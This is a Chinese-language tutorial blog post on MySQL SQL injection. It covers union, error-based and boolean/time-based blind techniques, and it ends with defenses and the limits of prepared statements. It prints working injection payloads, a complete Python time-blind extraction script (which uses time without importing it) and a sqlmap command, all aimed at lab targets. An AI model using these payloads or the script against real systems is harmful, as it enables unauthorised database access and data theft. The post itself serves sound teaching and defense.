---
title: "SQL 注入：从判断注入点到时间盲注"
description: "以 MySQL 为例，把 SQL 注入的三种回显形态串起来：联合查询、报错注入、布尔与时间盲注，以及预编译为什么不是万能药。"
date: 2026-11-28
tags: ["SQL注入", "漏洞原理", "Web安全"]
featured: true
---

这篇笔记记录一次完整的注入排查：从判断参数是否拼接，到三种不同的数据回显方式。示例均来自 DVWA 与 PortSwigger Labs 等授权靶场。

## 先判断：参数到底有没有进 SQL

很多人一上来就是 `sqlmap -u`，但真正决定效率的是先搞清楚三件事：**参数是否拼接**、**是否有回显**、**数据库权限多大**。

判断拼接最直接的办法，是让数据库做一道算术题：

```http
GET /product?id=1' AND '1'='1 HTTP/1.1
GET /product?id=1' AND '1'='2 HTTP/1.1
```

两次响应不同，说明单引号参与了 SQL 解析。数字型参数可以试 `1-0` 与 `1-1`：

```http
GET /product?id=2-1   # 返回 id=1 的内容 => 数字型
```

这里有个常见误区：**参数被引号包裹、报错被吞掉，不代表没有注入**。宽字节、二次注入、ORDER BY 位置、以及 `LIMIT` 后的数字，都可能是入口。判断的核心不是"有没有报错"，而是"我输入的字符有没有改变 SQL 的语义"。

## 三种回显形态

### 1. 有回显：联合查询

先用 `ORDER BY` 探列数，再用 `UNION SELECT` 把数据带到页面上：

```sql
1' ORDER BY 3-- -
1' UNION SELECT 1,database(),version()-- -
```

`UNION` 要求列数和类型对齐，遇到 `NULL` 时可以先用它占位。MySQL 中 `-- ` 后面必须跟一个空格，`#` 也可以作为注释。

### 2. 有报错：报错注入

当页面只返回数据库错误时，可以用报错函数把查询结果"夹带"出来：

```sql
1' AND extractvalue(1, concat(0x7e, (SELECT database())))-- -
1' AND updatexml(1, concat(0x7e, (SELECT user())), 1)-- -
```

限制也很明显：需要 MySQL 5.1 以上、错误信息没有被统一拦截，且单次回显长度有限。遇到长结果就 `SUBSTR` 分段读取。

### 3. 无回显：布尔盲注与时间盲注

页面既不回显数据也不报错，只剩"真 / 假"两种状态，这就是盲注。

布尔盲注靠构造条件，观察页面差异：

```sql
1' AND (SELECT SUBSTR(database(),1,1))='d'-- -
```

时间盲注则用 `SLEEP()` 把条件编码进响应时间：

```sql
1' AND IF(SUBSTR(database(),1,1)='d', SLEEP(2), 0)-- -
```

手工一位一位猜太慢，脚本化时用二分法能把字符集从 95 次压缩到 7 次左右：

```python
import requests

URL = "http://lab.local/item.php"
TRUE_DELAY = 2.2

def hit(payload: str) -> bool:
    start = time.time()
    requests.get(URL, params={"id": payload}, timeout=10)
    return time.time() - start > TRUE_DELAY

def extract(sql: str) -> str:
    result = ""
    for pos in range(1, 33):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            payload = f"1' AND IF(ASCII(SUBSTR(({sql}),{pos},1))>{mid},SLEEP(2),0)-- -"
            if hit(payload):
                low = mid + 1
            else:
                high = mid
        if low == 32:
            break
        result += chr(low)
    return result

print(extract("SELECT database()"))
```

脚本本身不复杂，难的是**把 HTTP 细节处理干净**：Cookie、CSRF token、连接复用、超时阈值。阈值定小了误报，定大了跑一晚上。

## 工具只是加速，不是替代理解

当注入点藏在复杂的请求里时，可以把整个请求保存成文件交给 sqlmap：

```bash
sqlmap -r request.txt --batch --level 3 --risk 2 --dbms=mysql
```

但工具给出的 `Payload` 需要你能解释：为什么这里能用 `UNION`，为什么那里只能盲注，`--tamper` 又在绕什么。否则换一个 WAF 就又不会了。

## 防御：预编译不是万能药

预编译（参数化查询）能解决绝大多数"数据被当成 SQL 代码"的问题，但下面这些场景它管不了：

| 场景 | 为什么预编译无效 | 正确做法 |
| --- | --- | --- |
| 表名、列名、排序字段 | 标识符不能作为参数绑定 | 白名单映射 |
| `ORDER BY ?` | 占位符会被当成字符串常量 | 只允许枚举值 |
| 拼接 `IN (?)` | 参数个数不固定 | 动态生成等量占位符 |
| 存储过程内部拼接 | 动态 SQL 在库内执行 | 同样参数化 |
| PDO 模拟预处理 | 客户端拼接，仍可能注入 | 关闭 `ATTR_EMULATE_PREPARES` |

除了参数化，还应该叠加：

- **最小权限**：Web 账号只保留 `SELECT/INSERT/UPDATE`，不给 `FILE`、`SUPER`；
- **错误信息收敛**：对外统一报错页，详细日志只进内网；
- **输入校验**：能枚举的参数就枚举，不要接受自由文本；
- **WAF 作为减速带**：它能抬高成本，但不能当作修复。

## 小结

SQL 注入的形态在变，判断路径其实很稳定：**找入口 → 判断回显 → 估计权限 → 选择读取方式**。把这四步走顺，比记住一百个 payload 更有用。
